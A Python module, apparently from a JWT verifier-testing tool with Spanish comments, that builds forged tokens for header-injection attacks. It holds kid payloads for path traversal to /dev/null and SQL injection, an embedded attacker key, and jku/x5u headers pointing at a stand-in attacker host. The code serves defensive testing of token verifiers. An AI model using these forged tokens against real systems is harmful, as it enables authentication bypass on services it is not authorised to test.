"""Ataque: inyeccion en cabeceras que eligen la clave (kid, jwk, jku, x5u).

Estas cabeceras le dicen al verificador QUE clave usar. Si confia en ellas sin
restriccion, un atacante le hace usar una clave que controla:

  - kid: apunta a un archivo predecible (p.ej. /dev/null -> clave vacia) o
    inyecta SQL para que la consulta de la clave devuelva lo que el quiere.
  - jwk: incrusta su propia clave publica en el propio token.
  - jku / x5u: apunta a una URL suya con su clave.

clpip genera un token firmado con una clave de ATACANTE (efimera, generada al
vuelo) o con clave vacia, segun el caso, para comprobar que tu verificador
ignora estas cabeceras y lo rechaza. No necesita entradas del usuario.
"""

from __future__ import annotations

from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.primitives import serialization

from ..token import b64url_encode, encode_segment, hmac_sign
from ..signing import from_private_key
from .base import Case, Context, register

_ATTACKER_URL = "https://atacante.example/jwks.json"

_KID_PAYLOADS = {
    "path_traversal": "../../../../../../dev/null",
    "sql_union": "nonexistent' UNION SELECT 'x",
    "absolute_path": "/dev/null",
}


def _attacker_keypair():
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    priv_pem = key.private_bytes(
        serialization.Encoding.PEM,
        serialization.PrivateFormat.PKCS8,
        serialization.NoEncryption(),
    )
    numbers = key.public_key().public_numbers()
    n = numbers.n.to_bytes((numbers.n.bit_length() + 7) // 8, "big")
    e = numbers.e.to_bytes((numbers.e.bit_length() + 7) // 8, "big")
    jwk = {"kty": "RSA", "n": b64url_encode(n), "e": b64url_encode(e)}
    return priv_pem, jwk


@register("header_inject")
def generate(ctx: Context) -> list[Case]:
    cases: list[Case] = []

    # --- kid: rutas y SQL. Modela /dev/null firmando con clave vacia. ---
    for label, value in _KID_PAYLOADS.items():
        header = {"alg": "HS256", "typ": "JWT", "kid": value}
        token = hmac_sign(header, ctx.sample.payload, b"", "HS256")
        cases.append(Case(
            category="header_inject",
            name=f"header_inject/kid_{label}",
            token=token,
            description=f"kid malicioso ({label}) con clave vacia",
        ))

    # --- jwk / jku / x5u: todas firmadas con una clave de atacante efimera. ---
    priv_pem, jwk = _attacker_keypair()
    sign = from_private_key(priv_pem, "RS256")

    cases.append(Case(
        category="header_inject",
        name="header_inject/embedded_jwk",
        token=sign({"typ": "JWT", "jwk": jwk}, ctx.sample.payload),
        description="clave publica del atacante incrustada en el header jwk",
    ))
    cases.append(Case(
        category="header_inject",
        name="header_inject/jku_url",
        token=sign({"typ": "JWT", "kid": "atacante", "jku": _ATTACKER_URL}, ctx.sample.payload),
        description="jku apuntando a un JWKS del atacante",
    ))
    cases.append(Case(
        category="header_inject",
        name="header_inject/x5u_url",
        token=sign({"typ": "JWT", "kid": "atacante", "x5u": _ATTACKER_URL}, ctx.sample.payload),
        description="x5u apuntando a un certificado del atacante",
    ))

    return cases
